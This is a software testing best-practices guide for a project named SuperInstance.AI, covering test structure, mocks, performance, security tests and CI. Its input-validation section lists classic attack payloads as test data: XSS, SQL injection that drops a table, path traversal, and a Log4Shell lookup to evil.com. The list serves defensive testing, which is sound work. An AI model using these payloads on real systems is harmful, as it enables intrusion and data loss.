# SuperInstance.AI - Testing Best Practices Guide

**Version**: 1.0.0
**Last Updated**: 2026-01-15
**Maintained By**: Testing & Validation Agent

---

## Table of Contents

1. [Testing Philosophy](#testing-philosophy)
2. [Test Organization](#test-organization)
3. [Writing Effective Tests](#writing-effective-tests)
4. [Test Patterns](#test-patterns)
5. [Mock & Stub Strategies](#mock--stub-strategies)
6. [Performance Testing](#performance-testing)
7. [Security Testing](#security-testing)
8. [CI/CD Integration](#cicd-integration)
9. [Common Pitfalls](#common-pitfalls)
10. [Test Maintenance](#test-maintenance)

---

## Testing Philosophy

### Core Principles

1. **Test Isolation**: Each test should be completely independent
   - No shared state between tests
   - Setup and teardown for each test
   - Tests can run in any order

2. **Fast Feedback**: Tests should run quickly
   - Unit tests: <100ms each
   - Integration tests: <1s each
   - E2E tests: <10s each

3. **Clear Intent**: Test names should describe the scenario
   - `should return user when valid ID is provided`
   - `should throw error when database connection fails`

4. **Realistic Data**: Use representative test data
   - Don't use `foo`, `bar` - use meaningful values
   - Test with edge cases and boundary conditions

5. **One Assertion Per Test**: Keep tests focused
   - Each test should verify one behavior
   - Use `describe` blocks for related tests

---

## Test Organization

### Directory Structure

```
tests/
├── unit/                    # Fast, isolated tests
│   ├── workers/
│   │   ├── memory/
│   │   ├── slm-swarm/
│   │   └── langgraph/
│   └── packages/
│       ├── security/
│       └── character-sdk/
├── integration/             # Multi-component tests
│   ├── worker-communication/
│   ├── data-flow/
│   └── api-contracts/
├── e2e/                     # Full user journey tests
│   ├── vibe-coding-flow/
│   ├── agent-orchestration/
│   └── asset-generation/
├── performance/             # Load and stress tests
│   ├── load-testing/
│   ├── benchmarks/
│   └── memory-leaks/
├── security/                # Vulnerability tests
│   ├── penetration/
│   ├── authentication/
│   └── input-validation/
└── fixtures/                # Test data and mocks
    ├── data/
    ├── mocks/
    └── factories/
```

### File Naming

- Unit tests: `*.test.ts` or `*.spec.ts`
- Integration tests: `*.integration.test.ts`
- E2E tests: `*.e2e.test.ts`
- Performance tests: `*.bench.ts`

---

## Writing Effective Tests

### Test Structure (AAA Pattern)

```typescript
describe('UserService', () => {
  it('should create user with valid data', async () => {
    // Arrange - Set up the test
    const userData = {
      name: 'John Doe',
      email: 'john@example.com',
    };
    const expectedUser = { id: '123', ...userData };

    // Act - Execute the code under test
    const result = await userService.create(userData);

    // Assert - Verify the outcome
    expect(result).toEqual(expectedUser);
    expect(result.id).toBeDefined();
  });
});
```

### Test Coverage Targets

| Component | Target | Rationale |
|-----------|--------|-----------|
| Critical Services (P0) | 95%+ | Core platform functionality |
| Important Services (P1) | 90%+ | Key features and integrations |
| Supporting Services (P2) | 85%+ | Utility and helper functions |
| Optional Features (P3) | 70%+ | Nice-to-have functionality |

### What to Test

**DO Test:**
- ✅ Happy paths (expected behavior)
- ✅ Error cases (invalid input, failures)
- ✅ Edge cases (boundary values, empty inputs)
- ✅ Integration points (API contracts, database queries)
- ✅ Performance characteristics (response times, throughput)

**DON'T Test:**
- ❌ Third-party libraries (they should have their own tests)
- ❌ Implementation details (test behavior, not code)
- ❌ Trivial getters/setters
- ❌ Constants and configuration

---

## Test Patterns

### 1. Factory Pattern for Test Data

```typescript
// test/factories/user-factory.ts
export function createMockUser(overrides?: Partial<User>): User {
  return {
    id: generateId('user'),
    name: 'Test User',
    email: 'test@example.com',
    role: 'user',
    createdAt: Date.now(),
    ...overrides,
  };
}

// Usage in tests
it('should update user email', async () => {
  const user = createMockUser({ email: 'old@example.com' });
  const updated = await userService.updateEmail(user.id, 'new@example.com');
  expect(updated.email).toBe('new@example.com');
});
```

### 2. Builder Pattern for Complex Objects

```typescript
// test/builders/workflow-builder.ts
export class WorkflowBuilder {
  private workflow: Partial<WorkflowDefinition> = {};

  withId(id: string): this {
    this.workflow.id = id;
    return this;
  }

  withName(name: string): this {
    this.workflow.name = name;
    return this;
  }

  withNode(node: WorkflowNode): this {
    if (!this.workflow.nodes) this.workflow.nodes = [];
    this.workflow.nodes.push(node);
    return this;
  }

  build(): WorkflowDefinition {
    return {
      id: generateId('workflow'),
      name: 'Test Workflow',
      nodes: [],
      startNodeId: '',
      endNodeId: '',
      ...this.workflow,
    };
  }
}

// Usage
const workflow = new WorkflowBuilder()
  .withName('Complex Workflow')
  .withNode({ id: 'node1', type: 'agent' })
  .withNode({ id: 'node2', type: 'agent' })
  .build();
```

### 3. Mock Pattern for External Dependencies

```typescript
// test/mocks/database-mock.ts
export function createMockDatabase() {
  const data = new Map<string, any>();

  return {
    async get(key: string) {
      return data.get(key);
    },
    async set(key: string, value: any) {
      data.set(key, value);
    },
    async delete(key: string) {
      return data.delete(key);
    },
    // Add spy methods for testing
    _getData() {
      return data;
    },
  };
}

// Usage in tests
it('should persist user to database', async () => {
  const mockDb = createMockDatabase();
  const userService = new UserService(mockDb);

  await userService.create({ name: 'John' });

  expect(mockDb._getData().size).toBe(1);
});
```

### 4. Context Pattern for Test Setup

```typescript
// test/context/test-context.ts
export class TestContext {
  public readonly env: MockEnv;
  public readonly db: Database;
  public readonly userService: UserService;

  constructor() {
    this.env = createMockEnv();
    this.db = new Database(this.env);
    this.userService = new UserService(this.db);
  }

  async cleanup() {
    await this.db.clear();
  }

  async withUser(overrides?: Partial<User>) {
    const user = createMockUser(overrides);
    await this.db.users.save(user);
    return user;
  }
}

// Usage in tests
describe('UserEndpoints', () => {
  let ctx: TestContext;

  beforeEach(() => {
    ctx = new TestContext();
  });

  afterEach(async () => {
    await ctx.cleanup();
  });

  it('should get user by ID', async () => {
    const user = await ctx.withUser({ name: 'Alice' });
    const response = await userEndpoints.getById(user.id);
    expect(response.body.name).toBe('Alice');
  });
});
```

---

## Mock & Stub Strategies

### When to Mock

**Mock When:**
- External API calls (OpenAI, Anthropic, etc.)
- Database operations (in unit tests)
- File system operations
- Time-dependent code
- Random number generation

**Don't Mock When:**
- Testing the integration itself
- The mock is more complex than the real implementation
- Testing performance characteristics

### Mock Example

```typescript
// Mocking an external AI provider
vi.mock('@anthropic-ai/sdk', () => ({
  Anthropic: vi.fn().mockImplementation(() => ({
    messages: {
      create: vi.fn().mockResolvedValue({
        content: [{ text: 'Mocked response' }],
      }),
    },
  })),
}));

// Test with mock
it('should call Anthropic API', async () => {
  const agent = new Agent('test-agent');
  const response = await agent.query('Hello');

  expect(Anthropic).toHaveBeenCalled();
  expect(response.text).toBe('Mocked response');
});
```

### Stub Example

```typescript
// Stubbing a method
it('should handle database errors gracefully', async () => {
  const db = new Database();
  const stub = vi.spyOn(db, 'getUser').mockRejectedValue(
    new Error('Database connection failed')
  );

  const userService = new UserService(db);
  const result = await userService.getUser('123');

  expect(result).toBeNull();
  stub.restore();
});
```

---

## Performance Testing

### Load Testing

```typescript
describe('Load Testing', () => {
  it('should handle 100 concurrent requests', async () => {
    const concurrentRequests = 100;
    const requests = Array.from({ length: concurrentRequests }, () =>
      fetch('/api/users')
    );

    const startTime = Date.now();
    const responses = await Promise.all(requests);
    const duration = Date.now() - startTime;

    expect(responses.every(r => r.ok)).toBe(true);
    expect(duration).toBeLessThan(5000); // Complete in <5s
  });
});
```

### Benchmark Testing

```typescript
import { bench, describe } from 'vitest';

describe('Memory Consolidation', () => {
  bench('should consolidate 1000 memories efficiently', async () => {
    const memories = Array.from({ length: 1000 }, () => generateMockMemory());
    await memorySystem.consolidate(memories);
  });

  bench('should recall episodes quickly', async () => {
    await memorySystem.recallEpisodes('entity1');
  });
});
```

### Memory Leak Testing

```typescript
it('should not leak memory during repeated operations', async () => {
  const initialMemory = process.memoryUsage().heapUsed;

  for (let i = 0; i < 1000; i++) {
    const agent = new Agent(`agent-${i}`);
    await agent.query('test');
  }

  // Force garbage collection if possible
  if (global.gc) global.gc();

  const finalMemory = process.memoryUsage().heapUsed;
  const memoryGrowth = finalMemory - initialMemory;

  // Allow some growth but not excessive
  expect(memoryGrowth).toBeLessThan(50 * 1024 * 1024); // 50MB
});
```

---

## Security Testing

### Input Validation Testing

```typescript
describe('Input Validation', () => {
  const maliciousInputs = [
    '<script>alert("xss")</script>',
    "'; DROP TABLE users; --",
    '../../../etc/passwd',
    '${jndi:ldap://evil.com/a}',
  ];

  maliciousInputs.forEach(input => {
    it(`should sanitize malicious input: ${input.slice(0, 20)}...`, async () => {
      const result = await service.processInput(input);
      expect(result).not.toContain('<script>');
      expect(result).not.toContain('DROP TABLE');
    });
  });
});
```

### Authentication Testing

```typescript
describe('Authentication', () => {
  it('should reject requests without valid token', async () => {
    const response = await fetch('/api/protected', {
      headers: {}, // No auth token
    });

    expect(response.status).toBe(401);
  });

  it('should reject expired tokens', async () => {
    const expiredToken = generateExpiredToken();
    const response = await fetch('/api/protected', {
      headers: { Authorization: `Bearer ${expiredToken}` },
    });

    expect(response.status).toBe(401);
  });

  it('should reject tokens with invalid signatures', async () => {
    const tamperedToken = generateToken() + 'tampered';
    const response = await fetch('/api/protected', {
      headers: { Authorization: `Bearer ${tamperedToken}` },
    });

    expect(response.status).toBe(401);
  });
});
```

### Authorization Testing

```typescript
describe('Authorization', () => {
  it('should allow admin to access admin endpoints', async () => {
    const adminToken = generateToken({ role: 'admin' });
    const response = await fetch('/api/admin/users', {
      headers: { Authorization: `Bearer ${adminToken}` },
    });

    expect(response.status).toBe(200);
  });

  it('should deny regular users from admin endpoints', async () => {
    const userToken = generateToken({ role: 'user' });
    const response = await fetch('/api/admin/users', {
      headers: { Authorization: `Bearer ${userToken}` },
    });

    expect(response.status).toBe(403);
  });
});
```

---

## CI/CD Integration

### GitHub Actions Workflow

```yaml
name: Test Suite

on:
  push:
    branches: [main, develop]
  pull_request:
    branches: [main, develop]

jobs:
  unit-tests:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3
      - uses: actions/setup-node@v3
        with:
          node-version: '18'
      - run: pnpm install
      - run: pnpm test:unit
      - uses: codecov/codecov-action@v3
        with:
          files: ./coverage/coverage-final.json

  integration-tests:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3
      - uses: actions/setup-node@v3
        with:
          node-version: '18'
      - run: pnpm install
      - run: pnpm test:integration

  e2e-tests:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3
      - uses: actions/setup-node@v3
        with:
          node-version: '18'
      - run: pnpm install
      - run: pnpm test:e2e

  performance-tests:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3
      - uses: actions/setup-node@v3
        with:
          node-version: '18'
      - run: pnpm install
      - run: pnpm test:performance
```

### Test Scripts in package.json

```json
{
  "scripts": {
    "test": "vitest",
    "test:unit": "vitest --config tests/unit/vitest.config.ts",
    "test:integration": "vitest --config tests/integration/vitest.config.ts",
    "test:e2e": "playwright test",
    "test:performance": "vitest --mode benchmark",
    "test:coverage": "vitest --coverage",
    "test:ci": "vitest run --coverage"
  }
}
```

---

## Common Pitfalls

### 1. Testing Implementation Details

❌ **Bad:**
```typescript
it('should set user.name to John', () => {
  user.setName('John');
  expect(user.name).toBe('John'); // Tests implementation
});
```

✅ **Good:**
```typescript
it('should update user profile', () => {
  user.updateProfile({ name: 'John' });
  const profile = user.getProfile();
  expect(profile.name).toBe('John'); // Tests behavior
});
```

### 2. Fragile Tests (Tight Coupling)

❌ **Bad:**
```typescript
it('should call database 3 times', async () => {
  await userService.create(userData);
  expect(db.query).toHaveBeenCalledTimes(3); // Fragile!
});
```

✅ **Good:**
```typescript
it('should create user successfully', async () => {
  const user = await userService.create(userData);
  expect(user.id).toBeDefined(); // Tests outcome
});
```

### 3. Not Testing Edge Cases

❌ **Bad:**
```typescript
it('should add numbers', () => {
  expect(add(1, 2)).toBe(3);
});
```

✅ **Good:**
```typescript
it('should add positive numbers', () => {
  expect(add(1, 2)).toBe(3);
});

it('should handle negative numbers', () => {
  expect(add(-1, -2)).toBe(-3);
});

it('should handle zero', () => {
  expect(add(0, 0)).toBe(0);
});

it('should handle decimal numbers', () => {
  expect(add(1.5, 2.3)).toBeCloseTo(3.8);
});
```

### 4. Ignoring Async Errors

❌ **Bad:**
```typescript
it('should handle errors', async () => {
  await userService.create(invalidData);
  // No assertion - test always passes!
});
```

✅ **Good:**
```typescript
it('should throw error for invalid data', async () => {
  await expect(userService.create(invalidData)).rejects.toThrow(
    'Invalid user data'
  );
});
```

---

## Test Maintenance

### Keeping Tests Healthy

1. **Regular Review**: Review tests monthly for outdated patterns
2. **Refactor Tests**: Refactor tests when refactoring code
3. **Remove Duplication**: Extract common test logic into helpers
4. **Update Fixtures**: Keep test data current with production schemas
5. **Monitor Flaky Tests**: Track and fix flaky tests immediately

### Test Metrics to Track

- **Coverage**: Percentage of code covered by tests
- **Pass Rate**: Percentage of tests passing
- **Execution Time**: How long tests take to run
- **Flaky Test Rate**: Percentage of tests that fail intermittently
- **Bug Detection Rate**: Percentage of bugs caught by tests

### When to Update Tests

- ✅ Adding new features → Add new tests
- ✅ Fixing bugs → Add regression tests
- ✅ Refactoring code → Update existing tests
- ✅ Changing APIs → Update integration tests
- ❌ Production incidents → Don't change tests, fix code

---

## Conclusion

Following these best practices will ensure that SuperInstance.AI has a robust, maintainable test suite that catches bugs early, provides confidence in deployments, and supports rapid development.

**Remember:**
- Tests are code too - treat them with the same care
- A failing test is a friend - it's preventing a bug
- Invest in test infrastructure - it pays dividends
- Keep tests fast - slow tests don't get run

**"Every test is a safeguard for the creator's vision."**
